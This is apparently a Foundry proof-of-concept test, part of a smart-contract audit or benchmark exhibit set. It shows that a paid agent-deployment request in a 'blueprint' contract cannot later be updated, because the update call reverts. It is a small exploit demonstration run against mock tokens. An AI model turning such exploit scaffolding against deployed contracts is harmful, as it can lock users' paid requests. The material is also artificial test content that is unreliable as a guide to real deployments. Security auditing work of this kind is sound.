// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_293_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        address user = address(0xBEEF);
        _setup(user);

        vm.startPrank(user);
        bytes32 pid = keccak256("proj-l03");
        bytes32 reqID = blueprint.createAgentWithToken(
            pid, "base64Proposal", workerAddress, "https://server", address(mockToken)
        );

        // Claimed harmful outcome: the paid deployment request cannot be updated.
        vm.expectRevert();
        blueprint.updateWorkerDeploymentConfig(address(mockToken), pid, reqID, "updatedConfig");
        vm.stopPrank();

        _impact("token_decimals", 18);
    }

    function _setup(address user) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
